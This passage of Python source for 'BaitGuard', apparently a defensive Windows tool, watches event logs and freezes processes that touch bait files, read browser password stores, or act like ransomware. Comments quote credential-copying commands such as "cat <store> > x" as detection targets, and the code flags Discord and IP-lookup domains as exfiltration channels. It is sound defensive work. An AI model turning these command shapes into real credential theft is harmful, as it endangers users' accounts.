        out.update({k: v for k, v in data.items() if k in DEFAULT_SETTINGS and type(v) is type(DEFAULT_SETTINGS[k])})
    if out["reaction"] not in REACTIONS:
        out["reaction"] = "freeze"
    if out["full_scan_days"] not in SCAN_DAYS:
        out["full_scan_days"] = 30
    if out["language"] not in LANGS:
        out["language"] = "auto"
    return out


def load_settings(data=None):
    """settings.json -> SETTINGS."""
    new = parse_settings(load_json(SETTINGS_FILE, {}) if data is None else data)
    SETTINGS.clear()
    SETTINGS.update(new)


def uninstall_baits():
    STOPPING.set()
    with GUARD_LOCK:  # let a running self-check finish first (it would place baits again)
        try:
            set_autostart(False)
        except Exception as e:
            log(f"Autostart entfernen fehlgeschlagen: {e}")
        enable_security_privilege()
        for s in load_state():
            try:
                remove_bait(s["path"], s.get("root"))
            except OSError as e:
                log(f"Konnte {s['path']} nicht entfernen: {e}")
        for path in load_json(STORES, []):
            try:
                unaudit_store(path)
            except Exception as e:
                log(f"Ueberwachung von {path} nicht entfernt: {e!r}")
        for path in load_json(USER_AUDIT, []):
            try:
                audit_renames(path, False)
            except Exception as e:
                log(f"Ueberwachung von {path} nicht entfernt: {e!r}")
        unblock_internet()  # do not leave firewall blocks orphaned
        try:
            before = load_json(AUDIT_BEFORE, None)
            if not before:
                set_audit(False)  # no record from before BaitGuard (older version): switch off as before
            for guid, v in (before or {}).items():  # back to exactly what the user had
                subprocess.run([sysexe("auditpol.exe"), "/set", f"/subcategory:{guid}",
                                f"/success:{'enable' if v & 1 else 'disable'}",
                                f"/failure:{'enable' if v & 2 else 'disable'}"],
                               check=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
        except Exception as e:
            log(f"auditpol zuruecksetzen fehlgeschlagen: {e}")
        shutil.rmtree(APP_DIR, ignore_errors=True)
    if getattr(sys, "frozen", False):  # a running .exe cannot delete itself: shortly afterwards
        subprocess.Popen(f'"{sysexe("cmd.exe")}" /d /c ping -n 4 127.0.0.1 >nul & rmdir /s /q "{PROGRAM_DIR}"',
                         creationflags=subprocess.CREATE_NO_WINDOW)


def set_autostart(enable):
    """Scheduled task: start with admin rights at every logon, without UAC prompt.
    Second trigger every minute = watchdog: if BaitGuard is killed, it runs again shortly after."""
    if enable:
        if getattr(sys, "frozen", False):
            exe = os.path.join(PROGRAM_DIR, 'BaitGuard.exe').replace("'", "''")
            action = f"New-ScheduledTaskAction -Execute '{exe}'"
        else:  # development mode: script directly (less secure, files live in the user folder)
            pythonw = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")
            action = (f"New-ScheduledTaskAction -Execute '{pythonw}' "
                      f"-Argument '\"{os.path.abspath(__file__)}\"'")
        import win32api
        user = win32api.GetUserNameEx(2).replace("'", "''")  # from the logon token, not from %USERNAME% (HKCU)
        ps = (f"$a={action};"
              f"$u='{user}';"
              "$t1=New-ScheduledTaskTrigger -AtLogOn -User $u;"
              "$t2=New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 1);"
              "$p=New-ScheduledTaskPrincipal -UserId $u -RunLevel Highest -LogonType Interactive;"
              # without these settings Windows ends the task after 72 h or on battery
              "$s=New-ScheduledTaskSettingsSet -ExecutionTimeLimit 0 -AllowStartIfOnBatteries "
              "-DontStopIfGoingOnBatteries -MultipleInstances IgnoreNew -RestartCount 999 "
              "-RestartInterval (New-TimeSpan -Minutes 1);"
              "Register-ScheduledTask -TaskName BaitGuard -Action $a -Trigger @($t1,$t2) -Principal $p "
              "-Settings $s -Force | Out-Null")
    else:
        ps = "Unregister-ScheduledTask -TaskName BaitGuard -Confirm:$false -ErrorAction SilentlyContinue"
    # Time limit: if WMI hangs (task scheduler runs through it), startup must not block forever
    powershell(ps, ("Microsoft.PowerShell.Utility", "ScheduledTasks"), check=True, capture_output=True,
               creationflags=subprocess.CREATE_NO_WINDOW, timeout=60)


def utc_stamp(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%S.000Z")


SEEN_LOCK = threading.Lock()
SEEN_MAX = [None]


def mark_seen(dt):
    """Everything up to here is reported: replay none of it at the next start."""
    with SEEN_LOCK:
        if SEEN_MAX[0] is not None and dt <= SEEN_MAX[0]:
            return
        SEEN_MAX[0] = dt
        with open(LAST_SEEN, "w") as f:
            f.write(dt.strftime("%Y-%m-%dT%H:%M:%S.%fZ"))


def flush_session(name):
    """Ask Windows to deliver the collected events of one event log session now. Returns the Windows error code."""
    trace = ctypes.windll.advapi32.ControlTraceW
    trace.argtypes = [ctypes.c_uint64, ctypes.c_wchar_p, ctypes.c_void_p, ctypes.c_ulong]
    size = 120 + 4096  # EVENT_TRACE_PROPERTIES (64 bit) + room for the log file name and the session name
    buf = ctypes.create_string_buffer(size)
    struct.pack_into("<I", buf, 0, size)  # Wnode.BufferSize
    struct.pack_into("<I", buf, 44, 0x20000)  # Wnode.Flags = WNODE_FLAG_TRACED_GUID
    struct.pack_into("<II", buf, 112, 120 + 2048, 120)  # LogFileNameOffset, LoggerNameOffset
    return trace(0, name, buf, 3)  # 3 = EVENT_TRACE_CONTROL_FLUSH


def flush_events():
    """Windows hands over events only once a second: enough time for a stealer to send what it read. Flushing
    often cuts the reaction from about 0.8 s to about 0.03 s (measured). If it fails, only the old delay is back."""
    # Sysmon, PowerShell 4104. Missing (Sysmon not installed, event log service restarting): try again every 5 s
    retry = {"EventLog-" + SYSMON_CHANNEL.replace("/", "-"): 0, "EventLog-Application": 0}
    failed = False
    while True:
        rc = flush_session("EventLog-Security")
        if bool(rc) != failed:
            failed = bool(rc)
            log(f"Info: Schnelle Reaktion nicht moeglich (Fehler {rc})" if rc else "Info: Schnelle Reaktion wieder aktiv")
        for name, when in retry.items():
            if time.time() >= when and flush_session(name):
                retry[name] = time.time() + 5
        time.sleep(5 if rc else 0.02)


class Watcher:
    """Subscribes to security events live and freezes anyone who touches a bait."""
    # 4656 = access requested (also DENIED), 4663 = access done, 4719 = audit changed, 1102 = log cleared
    IDS = "EventID=4656 or EventID=4663 or EventID=4719 or EventID=1102"
    QUERY = f"*[System[({IDS})]]"
    # Sysmon (optional): 1 = process start (ClickFix), 9 = raw disk read, 10 = access to the
    # BaitGuard process, 20 = WMI autostart, 22 = DNS query (Telegram/Discord/upload sites),
    # 11/26 = file created/deleted in Documents & co. (ransomware behavior)
    SYSMON_IDS = "EventID=1 or EventID=9 or EventID=10 or EventID=11 or EventID=20 or EventID=22 or EventID=26"
    SYSMON_QUERY = f"*[System[({SYSMON_IDS})]]"
    # Defender: 1116 malware found, 5001 real-time protection off, 5007 setting/exclusion changed,
    # 5010/5012 scan off, 5013 tamper protection blocked a disable attempt, 1015 suspicious
    # behavior, 1117 removed, 1118/1119 removal failed, 1121 attack surface rule blocked
    DEFENDER_IDS = ("EventID=1116 or EventID=5001 or EventID=5007 or EventID=5010 or EventID=5012 or EventID=5013"
                    " or EventID=1015 or EventID=1117 or EventID=1118 or EventID=1119 or EventID=1121")

    def __init__(self, out_queue):
        self.q = out_queue
        self.own_pid = os.getpid()
        self.seen = {}
        self.parents = {}  # pid (Sysmon event 1) -> (parent pid, parent exe, own exe, start time): PIDs get reused
        # reader that had already ended when its read event came, and whose start event (with the parent) had
        # not arrived yet: pid -> (event, what, time). The start event that follows then stops the starter.
        self.gone = {}
        self.replay_after = None  # replay: everything up to here was already reported live
        self.planned_stop = False  # last stop was planned (setup/update/user): do not replay its process access
        self.paths, self.ids = set(), set()
        self.sub = self.sysmon_sub = self.defender_sub = self.ps_sub = None
        self.sysmon_alive = True
        self.broken = False
        self.raw_logged = set()  # programs whose raw disk access is already logged
        self.counts, self.counts_t = {}, time.time()  # events per type: shows in the log what costs CPU
        self.counts_lock = threading.Lock()
        self.stores = []  # [(path_lower, name)] real password stores with read auditing
        self.store_ids = {}  # file ID -> name of the store (hardlinks, G58-1)
        self.user_roots = []  # normcase user folders with rename/delete auditing (end with a backslash)
        self.once = {}  # key -> time: report only once (per PID, path, domain ...)
        self.ps_parts = {}  # ScriptBlockId -> {part number: text}: long scripts come in parts
        self.ransom = {}  # pid -> times of suspicious file changes

    def update(self, state):
        paths = {s["path"].lower() for s in state} | {s["root"].lower() for s in state if s.get("root")}
        ids = {tuple(i) for s in state for i in s.get("ids", [])}
        self.paths, self.ids = paths, ids  # assign new objects: the callback thread reads in parallel

    def is_bait(self, object_name):
        if not object_name:
            return False
        if object_name.lower() in self.paths:
            return True
        return file_ident(object_name) in self.ids  # moved, hardlink, shadow copy

    def start(self):
        import win32evtlog
        self.sub = win32evtlog.EvtSubscribe("Security", win32evtlog.EvtSubscribeToFutureEvents,
                                            Query=self.QUERY, Callback=self._on_event)
        try:
            self.sysmon_sub = win32evtlog.EvtSubscribe(SYSMON_CHANNEL, win32evtlog.EvtSubscribeToFutureEvents,
                                                       Query=self.SYSMON_QUERY, Callback=self._on_event)
        except Exception:
            self.sysmon_sub = None  # Sysmon not installed
        try:
            self.defender_sub = win32evtlog.EvtSubscribe(DEFENDER_CHANNEL, win32evtlog.EvtSubscribeToFutureEvents,
                                                         Query=f"*[System[({self.DEFENDER_IDS})]]",
                                                         Callback=self._on_event)
        except Exception:
            self.defender_sub = None  # other antivirus instead of Defender
        try:
            self.ps_sub = win32evtlog.EvtSubscribe(PS_CHANNEL, win32evtlog.EvtSubscribeToFutureEvents,
                                                   Query="*[System[(EventID=4104)]]", Callback=self._on_event)
        except Exception:
            self.ps_sub = None

    def replay_since(self, since):
        """Replay accesses that happened while BaitGuard was not running."""
        import win32evtlog
        self.replay_after = since
        when = f"TimeCreated[@SystemTime>='{utc_stamp(since)}']"
        for channel, ids in (("Security", self.IDS), (SYSMON_CHANNEL, self.SYSMON_IDS),
                             (DEFENDER_CHANNEL, self.DEFENDER_IDS), (PS_CHANNEL, "EventID=4104")):
            try:
                h = win32evtlog.EvtQuery(channel, win32evtlog.EvtQueryChannelPath, f"*[System[({ids}) and {when}]]")
            except Exception:
                continue
            while True:
                batch = win32evtlog.EvtNext(h, 50)
                if not batch:
                    break
                for evt in batch:
                    try:
                        self._process(win32evtlog.EvtRender(evt, win32evtlog.EvtRenderEventXml), live=False)
                    except Exception as e:  # a broken event must not abort the replay
                        log(f"Fehler beim Nachmelden: {e!r}")

    def _on_event(self, action, _ctx, evt):
        import win32evtlog
        if action == win32evtlog.EvtSubscribeActionError:
            self.broken = True  # guard_loop subscribes again
            return
        if action != win32evtlog.EvtSubscribeActionDeliver:
            return
        try:
            self._process(win32evtlog.EvtRender(evt, win32evtlog.EvtRenderEventXml), live=True)
        except Exception as e:  # callback must never die, otherwise monitoring ends
            log(f"Fehler im Ereignis-Handler: {e!r}")

    def _process(self, xml_text, live):
        ev = parse_event(xml_text)
        k = f'{ev["provider"].split("-")[-1]} {ev["id"]}'
        self.counts[k] = self.counts.get(k, 0) + 1
        if time.time() - self.counts_t > 600:
            with self.counts_lock:  # several event-log callbacks run in parallel: report once, not twice
                due = time.time() - self.counts_t > 600
                if due:
                    counts, self.counts, self.counts_t = self.counts, {}, time.time()
            if due:
                top = sorted(counts.items(), key=lambda x: -x[1])[:6]
                line = "Ereignisse (10 min): " + ", ".join(f"{n} x {k}" for k, n in top)
                log_summary(line[:20], line)  # key = line start, so counts that differ by a few still dedup
                threading.Thread(target=cpu_report, daemon=True).start()  # not in the callback: samples 5 s
        if not live and self.replay_after and ev["time"] and ev["time"] <= self.replay_after:
            return  # already reported live (query rounds down to whole seconds)
        if ev["provider"] == DEFENDER_PROVIDER:
            problem = defender_problem(ev)
            # 1121 often reports the same blocked file every second
            if problem and (ev["id"] != 1121 or self._once(("1121", ev["data"].get("Path", "").lower()), 3600)):
                path = ev["data"].get("Path") or ""
                if "\n" in first_place(path):
                    log("Info: " + path)  # the warning itself only names the first place
                self.report("Windows Defender", problem, alarm=ev["id"] not in (1117, 1121))
            return
        if ev["provider"] == "Microsoft-Windows-PowerShell":
            if ev["id"] == 4104 and SETTINGS["guard_powershell"]:
                self._ps_block(ev, xml_text, live)
            return
        if ev["id"] == 4719 and FILE_SYSTEM_AUDIT.lower() in xml_text.lower():
            if own_audit_change(ev["time"]):
                return  # BaitGuard turned on auditing itself
            self.report("Windows-Dateiueberwachung", "wurde geaendert (evtl. abgeschaltet)")
            return
        if ev["id"] == 1102:
            self.report("Windows-Sicherheitsprotokoll", "wurde geloescht - jemand verwischt Spuren")
            return
        if ev["provider"] == "Microsoft-Windows-Sysmon":
            self._sysmon(ev, live)
            return
        if ev["id"] in (4656, 4663):
            store = store_hit(ev["object"], self.stores)
            if not store and ev["id"] == 4663 and self.store_ids and ev["object"].lower() not in self.paths:
                fid = file_ident(ev["object"])  # only events for audited files reach here: rare, not per browser read
                store = fid and self.store_ids.get(fid[0])
            if store:  # before is_bait: browsers read constantly, file_ident per event would be expensive
                if ev["id"] == 4663 and SETTINGS["guard_stores"]:
                    self._store_read(ev, store, live)
                return
        if ev["id"] not in (4656, 4663):
            return
        if not self.is_bait(ev["object"]):
            if ev["id"] == 4663 and ev["mask"] & DELETE and self.user_roots:
                self._renamed(ev, live)
            return
        what = access_text(ev["mask"], ev["failed"])
        self._act(ev, what, live)

    def _sysmon(self, ev, live):
        proc = ev["process"].lower()
        # Installed programs (Program Files, only admins write there) read SMART data raw (L-Connect,
        # HWiNFO) or hook into all processes (Windhawk). Bait accesses are still frozen.
        # Otherwise only signed ones: some installers leave subfolders writable for all. Event 10 (access to
        # BaitGuard) stays allowed: without admin rights nobody gets access there anyway, overlays/injectors do.
        if ev["id"] != 1 and proc.startswith(ADMIN_PREFIXES) and (ev["id"] == 10 or proc.startswith(WIN_PREFIX) or is_signed(ev["process"])):
            return  # check process start anyway: pwsh.exe lives in Program Files
        if ev["id"] in (11, 26):
            self._ransom(ev, live)
            return
        if ev["id"] == 9:
            # Only log raw access, never freeze: Windows (SearchHost, WmiPrvSE) and game anti-cheat
            # (Roblox, EasyAntiCheat) do this constantly. Password thieves read files normally -> baits catch them.
            if live and proc not in self.raw_logged:
                self.raw_logged.add(proc)
                log(f"Info: {ev['process']} liest die Festplatte roh ({ev['data'].get('Device')})")
        elif ev["id"] == 10:
            if not live and self.planned_stop:
                return  # setup/update killed the old BaitGuard (clean_exit lives in the admin folder)
            if not int(ev["data"].get("GrantedAccess") or "0", 0) & DANGEROUS_PROC_ACCESS:
                return
            if str(ev["data"].get("TargetProcessId", self.own_pid)) != str(self.own_pid):
                return  # whoever starts a new BaitGuard.exe gets full rights on that child: normal, not an attack
            if in_system_dir(proc):
                return  # csrss, svchost (UAC service), lsass open every new process with full rights
            if classify(ev["process"], ev["pid"], self.own_pid) == "signed":
                return  # anti-cheat (Roblox, EAC) and overlays open all processes - no alarm
            if is_updater(ev["pid"], ev["process"]):
                return  # own updater kills the old version
            ev["object"] = "BaitGuard"
            self._act(ev, "versucht BaitGuard zu beenden/anzuhalten/zu manipulieren", live)
        elif ev["id"] == 1:
            pp = ev["data"].get("ParentProcessId")
            if pp and str(pp).isdigit():  # every start: a short-lived reader can be any program (type, certutil, ls)
                pimg, start = ev["data"].get("ParentImage", ""), ev["time"].timestamp() if ev["time"] else time.time()
                if not os.path.isabs(pimg):
                    # Sysmon writes "-" when it could not name the parent, sometimes even while it runs (G51-2): ask
                    # Windows, but only a process older than the child counts. Otherwise no path = never a target,
                    # or whatever now owns that PID gets frozen (G50-1 froze Hansard's node.exe)
                    pimg = starter_exe(int(pp), start)
                self.parents[ev["pid"]] = (int(pp), pimg, ev["process"], start)
                if len(self.parents) > 500:
                    self.parents.pop(next(iter(self.parents)))
            g = self.gone.pop(ev["pid"], None)
            if g and time.time() - g[2] < 30 and self._parent(ev["pid"], g[0]["process"]):
                self._act(g[0], g[1], live)  # the read came first: now the starter is known, stop it
            cmd = ev["data"].get("CommandLine", "")
            # own key: a read event of the same pid that came first must not use up this hit
            if SETTINGS["guard_stores"] and copy_store_match(ev["process"], cmd) and self._once(("copy", ev["pid"]), 600):
                ev["object"] = cmd[:300]
                self._act(ev, "kopiert Passwoerter/Cookies mit einem Kopierprogramm", live)
                if live:  # the shell around it may redirect the copy: "bash -c 'cat <store> > x'" (G58-4)
                    threading.Thread(target=self._take_copies, daemon=True, args=(
                        cmd + " " + ev["data"].get("ParentCommandLine", ""), ev["data"].get("CurrentDirectory"))).start()
            elif (live and SETTINGS["guard_stores"] and shell_redirect(ev["process"])
                    and STORE_CMD_RE.search(long_paths(cmd)) and self._once(("copy", ev["pid"]), 600)):
                # cmd /c type <store> > x, Copy-Item <store> x, [IO.File]::Copy(...) copy without a copy tool (G58-4,
                # B62-1); the read event freezes the shell, this finds the file. Safe: only SHA-equal copies move
                threading.Thread(target=self._take_copies, args=(cmd, ev["data"].get("CurrentDirectory")),
                                 daemon=True).start()
            elif clickfix_match(ev["process"], ev["data"].get("ParentImage", ""), cmd) and self._once(("cmd", ev["pid"]), 600):
                ev["object"] = cmd[:300]
                self._act(ev, "Verdaechtiger Befehl aus Ausfuehren-Dialog/Explorer (ClickFix?)", live)
        elif ev["id"] == 20:
            d = ev["data"]
            dest = d.get("Destination", "")
            target = command_target(dest)
            if (d.get("Type", "").lower() in ("command line", "script") and d.get("Operation", "").lower() == "created"
                    and not trusted_target(target)):
                self.report("WMI", f"Versteckter Autostart ueber WMI angelegt: {dest[:300]}")
                threading.Thread(target=lambda: defender_scan(target) and self.report(
                    target, "(WMI-Autostart) ist Schadsoftware - Defender hat sie entfernt"), daemon=True).start()
            else:
                self.report("WMI", f"Ereignis-Verbraucher {d.get('Operation', '')}: {d.get('Name', '')} "
                                   f"({d.get('Type', '')}) {dest[:200]}", alarm=False)
        elif ev["id"] == 22 and SETTINGS["guard_dns"]:
            domain = ev["data"].get("QueryName", "")
            dl = domain.lower().rstrip(".")
            # DNS alone is a weak signal (launchers/mods load from Discord CDN, paste services):
            # never freeze, only log Discord; "<unknown process>" can be a reused PID
            bad = (not proc.startswith("<") and not os.path.basename(proc).startswith("python")
                   and os.path.basename(proc) not in SCRIPT_HOSTS and not in_system_dir(proc)
                   and not any(dl == s or dl.endswith("." + s) for s in IP_LOOKUP + ("discord.com", "discordapp.com"))
                   and classify(ev["process"], ev["pid"], self.own_pid) == "freeze")
            if bad:
                if self._once(("dns", ev["pid"]), 600):
                    self.report(f"{ev['process']} (PID {ev['pid']})", f"kontaktiert {domain} - typischer Versandweg "
                                "von Datendieben. NICHT eingefroren. Kennst du das Programm nicht: beenden und PC scannen")
            elif self._once(("dns", proc, dl)):
                log(f"Info: {ev['process']} (PID {ev['pid']}) fragt {domain} ab")

    def _ransom(self, ev, live):
        """Many documents deleted in a short time or newly created as "name.docx.xyz" -> freeze."""
        if not live or not SETTINGS["guard_ransom"]:
            return
        path = ev["data"].get("TargetFilename", "")
        if ransom_hit(path, ev["id"]):
            self._ransom_count(ev, path, live)

    def _renamed(self, ev, live):
        """Security event 4663 DELETE in a user folder: renamed to "name.docx.xyz"? Works without Sysmon too."""
        if live and SETTINGS["guard_ransom"] and rename_hit(ev["object"], self.user_roots):
            self._ransom_count(ev, ev["object"], live)

    def _ransom_count(self, ev, path, live):
        if classify(ev["process"], ev["pid"], self.own_pid) != "freeze":
            return
        now = time.time()
        hits = [h for h in self.ransom.get(ev["pid"], []) if now - h[0] < RANSOM_WINDOW] + [(now, path, ev["id"])]
        self.ransom[ev["pid"]] = hits
        if len(self.ransom) > 200:  # do not grow forever
            self.ransom = {k: v for k, v in self.ransom.items() if now - v[-1][0] < RANSOM_WINDOW}
        if ransom_score(hits) >= RANSOM_LIMIT:
            self.ransom.pop(ev["pid"], None)
            ev["object"] = os.path.dirname(path)
            self._act(ev, f"veraendert/loescht viele Dateien in kurzer Zeit ({len(hits)} in {RANSOM_WINDOW} s) "
                          "- Ransomware?", live)

    def _store_read(self, ev, store, live):
        """Read access to a real password/cookie store (not a bait)."""
        proc = ev["process"].lower()
        name = os.path.basename(proc)
        # package_dir first: the origin lookup costs ~0.1 s, every other script host must freeze without it
        origin = process_origin(ev["pid"]) if package_dir(proc) and script_host(ev["process"]) else None
        if origin and own_app_helper(ev["process"], *origin):
            if self._once(("storelog", proc, store, datetime.date.today())):
                log(f"Info: {ev['process']} liest {store} (erlaubt)")
            return
        if script_host(ev["process"]):
            # main route of real stealers (python/node/powershell): freeze + block internet before the upload.
            # Your own script gets "Resume"; reaction "warn" in the settings only reports.
            if classify(ev["process"], ev["pid"], self.own_pid) == "freeze" and self._once(("store", ev["pid"]), 600):
                self._act(ev, f"liest echte Passwoerter/Cookies von {store}", live)
                if origin:  # Store app helper that failed the origin check: keep the real call as evidence (after freezing)
                    log(f"Info: Herkunft PID {ev['pid']}: {' '.join(origin[0])[:300]} | Ordner {origin[2]} | Starter {' < '.join(origin[1])}")
            return
        # Windows services and installed programs (only admins write there) may; thieves run from the user folder
        # (signed loader + foreign DLL: signed only counts for its own program there; Fishstrap reads the Roblox cookie)
        decision = classify(ev["process"], ev["pid"], self.own_pid)
        local, temp = os.environ.get("LOCALAPPDATA", "").lower(), os.environ.get("TEMP", "").lower() + "\\"
        if (decision in ("ignore", "alert")
                or decision == "signed" and name in STORE_OWNERS.get(store, ()) and not proc.startswith(temp)
                # Program Files is admin-only: unsigned tools there (Git's ls/cat/find) may read too. Script
                # hosts (python/node in Program Files) never get here: they are handled above.
                or in_system_dir(proc)
                or proc.startswith(ADMIN_PREFIXES) and (proc.startswith("c:\\windows\\systemapps\\")
                                                        or not scripted(self._starters(ev["pid"], ev["process"],
                                                                        ev["time"].timestamp() if ev.get("time") else None),
                                                         self.own_pid))
                or store == "Roblox" and proc in {os.path.join(local, "fishstrap", "fishstrap.exe"),
                                                  os.path.join(local, "bloxstrap", "bloxstrap.exe")}):
            if self._once(("storelog", proc, store, datetime.date.today())):
                log(f"Info: {ev['process']} liest {store} (erlaubt)")
            return
        if self._once(("store", ev["pid"]), 600):
            self._act(ev, f"liest echte Passwoerter/Cookies von {store}", live)

    def _starters(self, pid, exe, at=None):
        """Programs above pid. A helper like Git's cat is often gone before its read event arrives: then take the
        starter from its Sysmon start event; unknown stays [None] (= suspicious, _act waits for the start event)."""
        chain = process_origin(pid)[1]
        info = None if chain else self._parent(pid, exe, at)  # at: stale same-program entry is no starter (B52-1)
        if info:
            ppid, pexe, start = info
            chain = [pexe or None] + (process_origin(ppid)[1] if starter_alive(ppid, pexe, start) else [])
        return chain or [None]

    def _take_copies(self, cmd, cwd=None):
        """The copy may finish after its start event: look a few times, put each finished copy into
        quarantine (admins only), so the thief's second step - sending it out - finds nothing (G54-1)."""
        failed = set()
        for _ in range(20):
            for f in staged_copies(cmd, cwd=cwd):
                if quarantine_file(f, copy=True):
                    self.report(f, "Abgezweigte Passwortdatenbank in Quarantaene verschoben", label="ABGEWEHRT")
                    failed.discard(f)
                else:  # the frozen writer may still hold it open: retry, judge at the end
                    failed.add(f)
            time.sleep(0.5)
        for f in sorted(failed):
            if os.path.exists(f):  # never silent: the copy stays (G58-2)
                log(f"Kopie einer Passwortdatenbank nicht in Quarantaene verschiebbar: {f}")

    def _parent(self, pid, exe, at=None):
        """(parent pid, parent exe, start time) from pid's Sysmon start event, only if that event was really
        about exe: a thief can get the PID of an older process, whose starter must not be blamed (G51-1).
        at = time of the access: a start event more than 2 min older belongs to an earlier run of the same
        program under this PID (its own start event is still on the way), not to the reader."""
        e = self.parents.get(pid)
        if e and os.path.normcase(e[2] or "") == os.path.normcase(exe or "") and (at is None or at - e[3] < 120):
            return e[0], e[1], e[3]
        return None

    def _ps_block(self, ev, xml_text, live):
        """PowerShell script block (4104): long scripts come in parts, check only when complete."""
        d = ev["data"]
        bid, total = d.get("ScriptBlockId", ""), int(d.get("MessageTotal") or 1)
        text = d.get("ScriptBlockText", "")
        # shortcut: huge scripts (>100 parts) only partly checked, memory stays small
        if 1 < total <= 100:
            parts = self.ps_parts.setdefault(bid, {})
            parts[int(d.get("MessageNumber") or 1)] = text
            if len(self.ps_parts) > 50:
                self.ps_parts.pop(next(iter(self.ps_parts)))
            if len(parts) < total:
                return
            text = "".join(parts[k] for k in sorted(parts))
            self.ps_parts.pop(bid, None)
        if not ps_stealer_match(text):
            return
        m = re.search(r"<Execution ProcessID=['\"](\d+)", xml_text)
        pid = int(m.group(1)) if m else 0
        if not self._once(("ps", pid), 600):
            return
        exe = ""
        if live and pid:
            try:
                import psutil
                exe = psutil.Process(pid).exe()
            except Exception:
                pass
        ev.update(pid=pid, process=exe or "powershell.exe", object="PowerShell-Skript")
        if not pid:
            self.report("PowerShell-Skript", "stiehlt Passwoerter/Cookies und sendet sie ins Internet")
            return
        self._act(ev, "PowerShell-Skript stiehlt Passwoerter/Cookies und sendet sie ins Internet", live)

    def _once(self, key, ttl=None):
        """First time (or first time in ttl seconds) for this key?"""
        now = time.time()
        last = self.once.get(key)
        if last is not None and (ttl is None or now - last < ttl):
            return False
        if len(self.once) > 5000:  # do not grow forever
            self.once = {}
        self.once[key] = now
        return True

    @staticmethod
    def _block_net(pid, exe):
        if block_internet(exe):
            FW_BLOCKED[pid] = exe
        else:
            log(f"Internet-Sperre fuer {exe} fehlgeschlagen")

    def _act(self, ev, what, live):
        decision = classify(ev["process"], ev["pid"], self.own_pid)
        if decision == "ignore":
            return
        at = ev["time"].timestamp() if ev.get("time") else time.time()
        info = self._parent(ev["pid"], ev["process"], at)
        if (live and decision == "freeze" and SETTINGS["reaction"] != "warn" and info
                and not same_program(ev["pid"], ev["process"])):
            # esentutl/robocopy copy a store in 0.2 s, the event comes later: stop whoever started the copy
            ppid, pexe, start = info
            for _ in range(4):  # Git bash (MSYS) forks a shell per command: it ends together with the helper (G49-1)
                up = None if not pexe or starter_alive(ppid, pexe, start) else self._parent(ppid, pexe)
                if not up:
                    break
                ppid, pexe, start = up
            if pexe and not windows_host(pexe) and starter_alive(ppid, pexe, start) and classify(pexe, ppid, self.own_pid) == "freeze":
                if self._once(("parent-freeze", ev["pid"], ppid), ttl=60):  # one copy = several events: log it once
                    log(f"Kopierprogramm {os.path.basename(ev['process'])} war schon beendet - Starter wird gestoppt: {pexe} (PID {ppid})")
                ev.update(pid=ppid, process=pexe)
        if decision in ("signed", "freeze") and can_allow(ev["process"]) and is_allowed(ev["process"]):  # exactly this file (hash)
            if self._once(("allowed", ev["process"].lower(), what), ttl=3600):
                log(f"Info: {ev['process']} (PID {ev['pid']}) hat {ev['object']} {what} (immer erlaubt)")
            return
        ev["allowable"] = live and decision in ("signed", "freeze") and can_allow(ev["process"])
        now = datetime.datetime.now(datetime.timezone.utc)
        key = (ev["pid"], what)
        last = self.seen.get(key)
        if live and last and (now - last).total_seconds() < 10:
            return  # a program usually accesses several times: report only once
        self.seen[key] = now
        if len(self.seen) > 1000:  # do not grow forever
            self.seen = {k: v for k, v in self.seen.items() if (now - v).total_seconds() < 60}
        if not live:
            action = "nachgemeldet (BaitGuard lief nicht)"
        elif decision == "freeze" and SETTINGS["reaction"] != "warn" and not same_program(ev["pid"], ev["process"]):
            action = "Programm war schon beendet"  # PID reused meanwhile: never hit an innocent program
            if not self._parent(ev["pid"], ev["process"], at):  # its start event is still on the way: stop the starter then
                self.gone[ev["pid"]] = (dict(ev), what, time.time())
                if len(self.gone) > 200:
                    self.gone.pop(next(iter(self.gone)))
        elif decision == "freeze" and SETTINGS["reaction"] == "warn":
            action = "nur gewarnt (Einstellung)"
        elif decision == "freeze" and SETTINGS["reaction"] == "kill":
            starters = droppers(ev["pid"], self.own_pid)  # before killing: afterwards the parent can no longer be read
            kill_tree(ev["pid"])
            for d, _ in starters:
                kill_tree(d)
            action = "BEENDET" + "".join(f" + Starter beendet: {os.path.basename(x)}" for _, x in starters)
            for exe in [ev["process"]] + [x for _, x in starters]:
                threading.Thread(target=after_kill, args=(self, exe), daemon=True).start()
        elif decision == "freeze":
            action = freeze(ev["pid"])
            if action == "EINGEFROREN" and SETTINGS["block_internet"] and fw_blockable(ev["process"]):
                # netsh needs ~0.3 s: in the background, otherwise with many attackers each waits for the previous one
                threading.Thread(target=self._block_net, args=(ev["pid"], ev["process"]), daemon=True).start()
                action += " + Internet gesperrt"
            if action.startswith("EINGEFROREN"):
                threading.Thread(target=scan_offender, args=(self, ev["pid"], ev["process"]), daemon=True).start()
                for d, exe in droppers(ev["pid"], self.own_pid):
                    if freeze(d) == "EINGEFROREN":
                        DROPPERS.setdefault(ev["pid"], []).append(d)
                        action += f" + Starter eingefroren: {os.path.basename(exe)}"
                        log(f"Starter von PID {ev['pid']} mit eingefroren: {exe} (PID {d})")
                        threading.Thread(target=scan_offender, args=(self, d, exe), daemon=True).start()
        elif decision == "signed":
            action = "nur gewarnt (verifizierte App)"
        else:
            action = "nur gewarnt (Systemprozess)"
        reaction = (now - ev["time"]).total_seconds() if live and ev["time"] else None
        # kind picks the advice in the alert window (a real store or ransomware needs other advice than a bait)
        ev.update(what=what, action=action, reaction=reaction, frozen=action.startswith("EINGEFROREN"),
                  kind=alert_kind(what))
        log(f"{action}: {ev['process']} (PID {ev['pid']}) hat {ev['object']} {what}"
            + (f" - Reaktion {reaction:.2f} s" if reaction is not None else ""))
        self.q.put(ev)
        if live and ev["time"]:
            try:
                mark_seen(ev["time"])  # otherwise a restart shortly after reports the same access again
            except OSError:
                pass

    def report(self, obj, what, alarm=True, kind="", process="", allowable=False, label="MANIPULATION"):
        """Message without a freezable process. alarm=False: info only (shield stays green).
        kind="scan": Defender already scans, the alert window says so instead of "click Scan PC"."""
        if not alarm and not SETTINGS["log_info"]:
            return
        log(f"{label if alarm else 'INFO'}: {obj} {what}")  # label: MANIPULATION = attack on BaitGuard itself
        self.q.put({"object": obj, "what": what, "process": process, "pid": 0,
                    "action": "Manipulation" if alarm else "Info", "reaction": None, "frozen": False,
                    "alarm": alarm, "kind": kind, "allowable": allowable})


def own_audit_change(t):
